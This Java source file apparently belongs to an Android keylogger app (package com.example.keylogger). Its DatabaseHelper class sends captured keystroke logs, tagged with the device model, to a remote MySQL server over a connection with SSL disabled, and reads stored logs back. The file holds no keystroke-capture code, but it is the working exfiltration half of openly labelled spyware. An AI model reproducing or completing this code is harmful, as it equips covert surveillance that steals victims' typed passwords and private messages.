package com.example.keylogger;

import android.content.Context;
import android.os.AsyncTask;
import android.util.Log;

import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.PreparedStatement;
import java.sql.ResultSet;
import java.sql.SQLException;
import java.sql.Statement;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class DatabaseHelper {
    private static final String TAG = "DatabaseHelper";
    
    // Database configuration from DatabaseConfig
    private static final String DB_URL = DatabaseConfig.DB_URL;
    private static final String DB_USER = DatabaseConfig.DB_USER;
    private static final String DB_PASSWORD = DatabaseConfig.DB_PASSWORD;
    
    private static final String TABLE_NAME = DatabaseConfig.TABLE_NAME;
    
    private Context context;
    private ExecutorService executor;
    
    public DatabaseHelper(Context context) {
        this.context = context;
        this.executor = Executors.newSingleThreadExecutor();
    }
    
    public interface DatabaseCallback {
        void onSuccess(String message);
        void onError(String error);
    }
    
    public void testConnection(DatabaseCallback callback) {
        executor.execute(() -> {
            try {
                Class.forName("com.mysql.cj.jdbc.Driver");
                
                // Enhanced connection URL with additional parameters
                String enhancedUrl = DB_URL + "?useSSL=false&allowPublicKeyRetrieval=true&serverTimezone=UTC&autoReconnect=true&connectTimeout=30000&socketTimeout=30000";
                
                Connection connection = DriverManager.getConnection(enhancedUrl, DB_USER, DB_PASSWORD);
                
                if (connection != null && !connection.isClosed()) {
                    connection.close();
                    callback.onSuccess("Database connection successful");
                    Log.d(TAG, "Database connection test successful");
                } else {
                    callback.onError("Failed to establish database connection");
                }
            } catch (Exception e) {
                Log.e(TAG, "Database connection test failed", e);
                callback.onError("Database connection failed: " + e.getMessage());
            }
        });
    }
    
    public void createTableIfNotExists(DatabaseCallback callback) {
        executor.execute(() -> {
            try {
                Class.forName("com.mysql.cj.jdbc.Driver");
                String enhancedUrl = DB_URL + "?useSSL=false&allowPublicKeyRetrieval=true&serverTimezone=UTC&autoReconnect=true&connectTimeout=30000&socketTimeout=30000";
                Connection connection = DriverManager.getConnection(enhancedUrl, DB_USER, DB_PASSWORD);
                
                String createTableSQL = "CREATE TABLE IF NOT EXISTS " + TABLE_NAME + " (" +
                        "id INT AUTO_INCREMENT PRIMARY KEY, " +
                        "log_content TEXT NOT NULL, " +
                        "timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP, " +
                        "device_id VARCHAR(255), " +
                        "app_name VARCHAR(255)" +
                        ")";
                
                Statement statement = connection.createStatement();
                statement.execute(createTableSQL);
                
                statement.close();
                connection.close();
                
                callback.onSuccess("Table created/verified successfully");
                Log.d(TAG, "Table creation/verification successful");
                
            } catch (Exception e) {
                Log.e(TAG, "Table creation failed", e);
                callback.onError("Table creation failed: " + e.getMessage());
            }
        });
    }
    
    public void saveKeyLog(String logContent, DatabaseCallback callback) {
        executor.execute(() -> {
            try {
                Class.forName("com.mysql.cj.jdbc.Driver");
                String enhancedUrl = DB_URL + "?useSSL=false&allowPublicKeyRetrieval=true&serverTimezone=UTC&autoReconnect=true&connectTimeout=30000&socketTimeout=30000";
                Connection connection = DriverManager.getConnection(enhancedUrl, DB_USER, DB_PASSWORD);
                
                String insertSQL = "INSERT INTO " + TABLE_NAME + " (log_content, device_id, app_name) VALUES (?, ?, ?)";
                PreparedStatement preparedStatement = connection.prepareStatement(insertSQL);
                
                preparedStatement.setString(1, logContent);
                preparedStatement.setString(2, android.os.Build.MODEL); // Device model
                preparedStatement.setString(3, "Keylogger App");
                
                int rowsAffected = preparedStatement.executeUpdate();
                
                preparedStatement.close();
                connection.close();
                
                if (rowsAffected > 0) {
                    callback.onSuccess("Key log saved successfully");
                    Log.d(TAG, "Key log saved successfully");
                } else {
                    callback.onError("Failed to save key log");
                }
                
            } catch (Exception e) {
                Log.e(TAG, "Save key log failed", e);
                callback.onError("Save failed: " + e.getMessage());
            }
        });
    }
    
    public void getKeyLogs(DatabaseCallback callback) {
        executor.execute(() -> {
            try {
                Class.forName("com.mysql.cj.jdbc.Driver");
                String enhancedUrl = DB_URL + "?useSSL=false&allowPublicKeyRetrieval=true&serverTimezone=UTC&autoReconnect=true&connectTimeout=30000&socketTimeout=30000";
                Connection connection = DriverManager.getConnection(enhancedUrl, DB_USER, DB_PASSWORD);
                
                String selectSQL = "SELECT * FROM " + TABLE_NAME + " ORDER BY timestamp DESC LIMIT 100";
                Statement statement = connection.createStatement();
                ResultSet resultSet = statement.executeQuery(selectSQL);
                
                StringBuilder logs = new StringBuilder();
                while (resultSet.next()) {
                    logs.append("ID: ").append(resultSet.getInt("id"))
                        .append(", Content: ").append(resultSet.getString("log_content"))
                        .append(", Time: ").append(resultSet.getTimestamp("timestamp"))
                        .append("\n");
                }
                
                resultSet.close();
                statement.close();
                connection.close();
                
                callback.onSuccess(logs.toString());
                Log.d(TAG, "Key logs retrieved successfully");
                
            } catch (Exception e) {
                Log.e(TAG, "Get key logs failed", e);
                callback.onError("Retrieve failed: " + e.getMessage());
            }
        });
    }
    
    public void close() {
        if (executor != null && !executor.isShutdown()) {
            executor.shutdown();
        }
    }
}
